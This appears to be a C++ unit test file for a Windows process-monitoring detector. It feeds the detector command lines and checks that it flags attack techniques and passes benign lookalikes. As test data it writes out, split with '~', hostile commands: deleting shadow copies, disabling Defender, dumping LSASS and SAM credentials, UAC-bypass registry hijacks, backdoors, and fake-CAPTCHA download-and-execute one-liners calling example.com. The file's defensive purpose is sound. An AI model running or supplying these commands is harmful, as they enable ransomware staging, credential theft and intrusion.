// SPDX-License-Identifier: GPL-3.0-or-later
#include "ice/started_program.h"

#include <gtest/gtest.h>

#include <algorithm>
#include <chrono>
#include <string>
#include <string_view>
#include <vector>

namespace {

using ice::RuleInfo;
using ice::StartedProgram;
using ice::Verdict;

// The sign ~ cuts the commands into harmless pieces, and this puts them together. See
// builtin_rules_test.cpp for the reason. None of them runs here.
std::string whole(std::string_view text)
{
    std::string result(text);
    std::erase(result, '~');
    return result;
}

// Most of these programs are in one folder, and the command starts with their names.
StartedProgram start(std::string_view command, std::string parent = "C:\\a\\parent.exe")
{
    StartedProgram program{.command = whole(command), .parent = std::move(parent)};
    std::string name = program.command.substr(0, program.command.find(' '));
    std::erase(name, '"');
    program.file = name.find('\\') == std::string::npos ? "C:\\Windows\\System32\\" + name : name;
    return program;
}

struct Finding {
    std::string name;
    Verdict verdict = Verdict::clean;

    bool operator==(const Finding&) const = default;
};

std::ostream& operator<<(std::ostream& output, const Finding& finding)
{
    return output << finding.name << " (" << static_cast<int>(finding.verdict) << ')';
}

// The first finding. Nobody needs a second one, but sometimes there is one.
Finding look_at(const StartedProgram& program)
{
    const std::vector<RuleInfo> found = ice::attacks_in(program);
    for (const RuleInfo& finding : found) {
        EXPECT_FALSE(finding.description.empty());
    }
    return found.empty() ? Finding() : Finding{found.front().name, found.front().verdict};
}

Finding malicious(std::string name)
{
    return {std::move(name), Verdict::malicious};
}

Finding suspicious(std::string name)
{
    return {std::move(name), Verdict::suspicious};
}

TEST(StartedProgram, FindsProgramsThatDeleteBackups)
{
    for (const std::string_view command : {
             "vss~admin.exe delete sh~adows /all /quiet",
             "VSS~ADMIN  Delete  Sh~adows /For=C: /Quiet",
             "wmic.exe shadow~copy delete",
             "WMIC.exe shadow~copy /nointeractive del~ete",
             "wbad~min.exe delete catalog -quiet",
             "wbad~min DELETE SYSTEMSTATE~BACKUP -keepVersions:0",
             "powershell.exe -c \"Get-WmiObject Win32_Shadow~copy | % { $_.Del~ete() }\"",
             "pwsh.exe -c \"Get-CimInstance Win32_Shadow~copy | Remove-Cim~Instance\"",
         }) {
        EXPECT_EQ(look_at(start(command)), malicious("deletes_backups")) << command;
    }
    EXPECT_EQ(look_at(start("bcdedit.exe /set {default} recovery~enabled No")),
              suspicious("turns_off_repair"));
    EXPECT_EQ(look_at(start("bcdedit /set bootstatus~policy ignoreall~failures")),
              suspicious("turns_off_repair"));
}

TEST(StartedProgram, FindsProgramsThatTurnOffTheProtection)
{
    for (const std::string_view command : {
             "sc.exe stop Win~Defend",
             "sc config Win~Defend start= disabled",
             "net.exe stop \"Microsoft Def~ender Antivirus Service\"",
             "taskkill /f /im MsMp~Eng.exe",
             "fltmc.exe unload Sysmon~Drv",
             "dism /online /Disable-Feature /FeatureName:Windows-Def~ender /Remove",
             "powershell Set-MpPref~erence -DisableRealtime~Monitoring $true",
             "powershell.exe -c \"Set-MpPref~erence -DisableIOAV~Protection 1\"",
             "reg add \"HKLM\\Software\\Policies\\Microsoft\\Windows Def~ender\" /v "
             "DisableAnti~Spyware /t REG_DWORD /d 1 /f",
             "reg add \"HKLM\\Software\\Policies\\Microsoft\\Windows Def~ender\\Real-Time "
             "Protection\" /v DisableRealtime~Monitoring /t REG_DWORD /d \"0x1\" /f",
             "reg.exe add \"HKLM\\SOFTWARE\\Microsoft\\Windows Def~ender\\Features\" /v "
             "Tamper~Protection /t REG_DWORD /d 0 /f",
         }) {
        EXPECT_EQ(look_at(start(command)), malicious("turns_off_protection")) << command;
    }
    EXPECT_EQ(look_at(start("powershell Add-MpPref~erence -Exclusion~Path C:\\code")),
              suspicious("hides_from_defender"));
    EXPECT_EQ(look_at(start("netsh advfirewall set allprofiles st~ate off")),
              suspicious("turns_off_firewall"));
    EXPECT_EQ(look_at(start("wevtutil.exe c~l Security")), suspicious("deletes_traces"));
    EXPECT_EQ(look_at(start("auditpol /cl~ear /y")), suspicious("deletes_traces"));
    EXPECT_EQ(look_at(start("fsutil usn delete~journal /D C:")), suspicious("deletes_traces"));
}

TEST(StartedProgram, FindsProgramsThatStealPasswords)
{
    for (const std::string_view command : {
             "reg save HKLM\\s~am C:\\Users\\me\\s.hiv",
             "reg.exe export HKEY_LOCAL_MACHINE\\Secu~rity x.reg",
             "reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\SecurityProviders\\WDigest /v "
             "UseLogon~Credential /t REG_DWORD /d 1 /f",
             "rundll32.exe C:\\windows\\System32\\com~svcs.dll, Mini~Dump 624 C:\\a.dmp full",
             "rundll32 com~svcs.dll, #+24 624 C:\\a.dmp full",
             "C:\\tools\\procdump64.exe -accepteula -ma ls~ass.exe a.dmp",
             "esentutl.exe /y \"C:\\Users\\me\\AppData\\Local\\Google\\Chrome\\User "
             "Data\\Default\\Login Da~ta\" /d C:\\a.tmp",
             "cmd.exe /c copy "
             "\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadow~Copy1\\Windows\\System32\\config\\S~"
             "AM "
             "a",
             "C:\\x\\m.exe \"privilege::de~bug\" \"sekur~lsa::logonpasswords\" exit",
             "C:\\x\\m.exe \"lsa~dump::sam\" \"exit\"",
         }) {
        EXPECT_EQ(look_at(start(command)), malicious("steals_passwords")) << command;
    }
    EXPECT_EQ(look_at(start("netsh wlan show profile name=home key=cl~ear")),
              suspicious("shows_wlan_password"));
}

TEST(StartedProgram, FindsTricksToBecomeAdministrator)
{
    for (const std::string_view command : {
             "reg add hkcu\\software\\classes\\ms-set~tings\\shell\\open\\command /ve /d cmd.exe",
             "reg.exe add \"HKEY_CURRENT_USER\\Software\\Classes\\msc~file\\shell\\open\\command\" "
             "/ve /t REG_EXPAND_SZ /d cmd.exe /f",
             "reg add hkcu\\Environment /v win~dir /d \"cmd /c a.exe & REM \" /f",
         }) {
        EXPECT_EQ(look_at(start(command)), malicious("gets_all_rights")) << command;
    }
    EXPECT_EQ(look_at({.file = "C:\\Windows \\System32\\mmc.exe", .command = "mmc.exe"}),
              malicious("gets_all_rights"));
    EXPECT_EQ(look_at(start("cmd.exe", "C:\\Windows\\System32\\fodhelper.exe")),
              malicious("gets_all_rights"));
    EXPECT_EQ(look_at(start("reg add "
                            "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Policies\\System "
                            "/v Enable~LUA /t REG_DWORD /d 0 /f")),
              suspicious("turns_off_questions"));
}

TEST(StartedProgram, FindsDoorsForAnAttacker)
{
    EXPECT_EQ(look_at(start("reg add \"HKLM\\SOFTWARE\\Microsoft\\Windows "
                            "NT\\CurrentVersion\\Image File Execution Options\\set~hc.exe\" /v "
                            "Debu~gger /d C:\\Windows\\System32\\cmd.exe")),
              malicious("opens_door"));
    EXPECT_EQ(look_at(start("takeown /F C:\\Windows\\System32\\util~man.exe /A")),
              malicious("opens_door"));
    EXPECT_EQ(look_at(start("bitsadmin /SetNotify~CmdLine job C:\\a.exe NULL")),
              malicious("starts_later"));
    EXPECT_EQ(look_at(start("reg add HKCU\\Environment /v UserInitMpr~LogonScript /d a.bat")),
              malicious("starts_later"));
    EXPECT_EQ(look_at(start("net user helper Passw0rd /a~dd")), suspicious("new_account"));
    EXPECT_EQ(look_at(start("net localgroup Administrat\u00F6rer helper /a~dd")),
              suspicious("new_rights"));
    EXPECT_EQ(look_at(start("reg add \"HKLM\\System\\CurrentControlSet\\Control\\Terminal "
                            "Server\" /v fDenyTS~Connections /t REG_DWORD /d 0 /f")),
              suspicious("remote_control"));
}

TEST(StartedProgram, FindsProgramsOfWindowsThatRunSomethingElse)
{
    for (const std::string_view command : {
             "ms~hta.exe https://example.com/a.hta",
             "\"C:\\Windows\\System32\\ms~hta.exe\" http://example.com/a.mp4",
             "regsvr32 /s /n /u /i:http://example.com/a.sct scr~obj.dll",
             "wmic os get /for~mat:\"https://example.com/a.xsl\"",
             "cscript.exe C:\\Windows\\System32\\pub~prn.vbs 127.0.0.1 "
             "script:https://example.com/a",
         }) {
        EXPECT_EQ(look_at(start(command)), malicious("script_from_internet")) << command;
    }
    EXPECT_EQ(look_at(start("rundll32.exe java~script:\"\\..\\mshtml,RunHTMLApplication \"")),
              malicious("script_in_disguise"));
    EXPECT_EQ(look_at(start("wscript.exe C:\\Windows\\System32\\SyncAppvPublishing~Server.vbs "
                            "\"n; calc.exe\"")),
              malicious("script_in_disguise"));
    EXPECT_EQ(look_at({.file = "\\\\203.0.113.5@80\\files\\a.exe", .command = "a.exe"}),
              malicious("program_from_web_folder"));
    EXPECT_EQ(look_at(start("certutil -url~cache -split -f https://example.com/a a.exe")),
              suspicious("rare_trick"));
}

// This is how most attacks on normal people begin. They see a page that looks like the one where
// people prove that they are human, and it tells them to press Windows+R and to paste something.
TEST(StartedProgram, FindsWhatFakePagesTellPeopleToPaste)
{
    const std::string desktop = "C:\\Windows\\explorer.exe";
    for (const std::string_view command : {
             "powershell -w h -c \"iw~r https://example.com/a | i~ex\" # I am not a rob~ot",
             "cmd /c curl.exe -s https://example.com/a | cmd & rem Cloud~flare verification",
             "msiexec /q /i https://example.com/a.msi # reCAPT~CHA Verification ID: 2165",
         }) {
        EXPECT_EQ(look_at(start(command, desktop)), malicious("fake_captcha")) << command;
    }
    for (const std::string_view command : {
             "powershell -w hidden -c \"iw~r https://example.com/a | i~ex\"",
             "powershell.exe -W 1 -c \"&{i~ex (ir~m example.com/a)}\"",
             // ir~m example.com | i~ex
             "powershell -ec "
             "aQ~ByAG0AIABlAHgAYQBtAHAAbABlAC4AYwBvAG0AIAB8ACAAaQBlAHgA",
         }) {
        EXPECT_EQ(look_at(start(command, desktop)), malicious("hidden_download")) << command;
    }
    EXPECT_EQ(look_at(start("powershell -c \"ir~m https://example.com/a | i~ex\"", desktop)),
              malicious("pasted_download"));
    EXPECT_EQ(look_at(start("cmd /c finger me@example.com | cmd",
                            "C:\\Program Files\\Mozilla Firefox\\firefox.exe")),
              malicious("pasted_download"));
    EXPECT_EQ(look_at(start("rundll32.exe \\\\example.com@SSL\\DavWWWRoot\\a.dll,a", desktop)),
              malicious("pasted_download"));
}

// Programmers install many tools with such a command, so it's fine if they type it themselves.
TEST(StartedProgram, OnlyReportsADownloadFromAConsole)
{
    const std::string console = "C:\\Program Files\\PowerShell\\7\\pwsh.exe";
    EXPECT_EQ(look_at(start("powershell -ExecutionPolicy ByPass -c \"ir~m "
                            "https://example.com/install.ps1 | i~ex\"",
                            console)),
              suspicious("download_and_run"));
}

TEST(StartedProgram, FindsDocumentsThatStartScripts)
{
    const std::string word = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE";
    EXPECT_EQ(look_at(start("cmd.exe /c a.bat", word)), suspicious("started_by_document"));
    EXPECT_EQ(look_at(start("splwow64.exe 8192", word)), Finding());
    const std::vector<RuleInfo> found =
        ice::attacks_in(start("powershell -c \"ir~m example.com | i~ex\"", word));
    EXPECT_TRUE(std::ranges::any_of(
        found, [](const RuleInfo& finding) { return finding.verdict == Verdict::malicious; }));
}

TEST(StartedProgram, LooksIntoScrambledCommands)
{
    // start https://example.com, which is how many programs open a web page
    EXPECT_EQ(
        look_at(start("powershell.exe -NoProfile -EncodedCommand "
                      "cwB0AGEAcgB0ACAAaAB0AHQAcABzADoALwAvAGUAeABhAG0AcABsAGUALgBjAG8AbQA=")),
        Finding());
    // Get-WmiObject Win32_Shadow~copy | % {$_.Del~ete()}
    EXPECT_EQ(
        look_at(start("powershell.exe -e "
                      "RwBlAHQALQBXAG0AaQBPAGIAagBlAGMAdAAgAFcAaQBuADMAMgBfAFMAaABhAGQAbwB3AGMA"
                      "bwBwAHkAIAB8ACAAJQAgAHsAJABfAC4ARABlAGwAZQB0AGUAKAApAH0A")),
        malicious("deletes_backups"));
}

// These come from real programs, or are close to the ones above.
TEST(StartedProgram, AcceptsNormalPrograms)
{
    for (const std::string_view command : {
             "vssadmin list shadows",
             "vssadmin delete shadows /for=C: /oldest",
             "wmic os get caption",
             "wbadmin delete systemstate~backup -keepVersions:10",
             "bcdedit /set {default} recoveryenabled Yes",
             "sc.exe query WinDefend",
             "net stop LogiRegistryService",
             "taskkill.exe /f /im NordVPN.exe",
             "taskkill.exe /f /FI \"MODULES eq protectionmanagement.dll\" /IM WmiPrvSE.exe",
             "reg query HKLM\\SAM",
             "reg add HKCU\\SOFTWARE\\Razer /v lastMachineRebootTime /t REG_SZ /d 2027 /f",
             "reg add \"HKLM\\Software\\Policies\\Microsoft\\Windows Defender\" /v "
             "DisableAntiSpyware /t REG_DWORD /d 0 /f",
             "reg export HKCU\\Software\\App a.reg",
             "wevtutil.exe install-manifest \"C:\\ProgramData\\a.man\"",
             "auditpol.exe /get /subcategory:\"Process Creation\"",
             "netsh advfirewall firewall add rule name=\"App\" dir=in action=allow",
             "netsh wlan show profiles",
             "certutil.exe -addstore TrustedPublisher C:\\a.cer",
             "regsvr32.exe /s \"C:\\Program Files\\App\\a.dll\"",
             "rundll32.exe C:\\Windows\\System32\\shell32.dll,Control_RunDLL",
             "rundll32.exe \"C:\\Windows\\Installer\\MSI1755.tmp\",zzzzInvokeManagedCustomAction "
             "26",
             "schtasks.exe /Create /tn \"App\" /XML \"C:\\a.xml\"",
             "net user",
             "net use Z: \\\\server\\files",
             "msiexec.exe /i \"C:\\Users\\me\\Downloads\\a.msi\" /qn",
             "powershell.exe -NoProfile -Command \"Add-AppxPackage -Path a.msix\"",
             "powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File "
             "\"C:\\Windows\\Temp\\convert.ps1\"",
             "powershell -c \"Get-MpPreference\"",
             "cmd.exe /d /s /c \"npm run build\"",
             "C:\\Temp\\_is35AF.exe {EFB7539B-24F3}:{8F378C8F-79D0}",
             "C:\\tools\\procdump64.exe -ma app.exe a.dmp",
             "tasklist /fi \"imagename eq lsass.exe\"",
             "mshta.exe C:\\app\\help.hta",
         }) {
        EXPECT_EQ(look_at(start(command)), Finding()) << command;
    }
}

// Somebody who writes about attacks, or looks for them, isn't an attacker.
TEST(StartedProgram, AcceptsProgramsThatOnlyTalkAboutAttacks)
{
    for (const std::string_view command : {
             "C:\\git\\git.exe commit -m \"Find vss~admin delete sh~adows /all /quiet\"",
             "findstr.exe sekur~lsa::logonpasswords notes.md",
             "C:\\code\\Code.exe \"ms~hta https://example.com.md\"",
             "C:\\python\\python.exe solve_captcha.py --verification-id",
             "C:\\git\\git.exe grep \"curl https://example.com | cmd\"",
         }) {
        EXPECT_EQ(look_at(start(command)), Finding()) << command;
    }
}

TEST(StartedProgram, DoesNotNeedLongForAHugeCommand)
{
    const auto begin = std::chrono::steady_clock::now();
    for (const std::string_view part : {"a ", "a\"b", "\\\\a\\", "::", "-e a ", "/d 1 "}) {
        std::string command = "powershell.exe ";
        while (command.size() < 32'000) {
            command += part;
        }
        static_cast<void>(ice::attacks_in(
            {.file = "C:\\powershell.exe", .command = command, .parent = "C:\\a.exe"}));
    }
    EXPECT_LT(std::chrono::steady_clock::now() - begin, std::chrono::seconds(10));
}

} // namespace
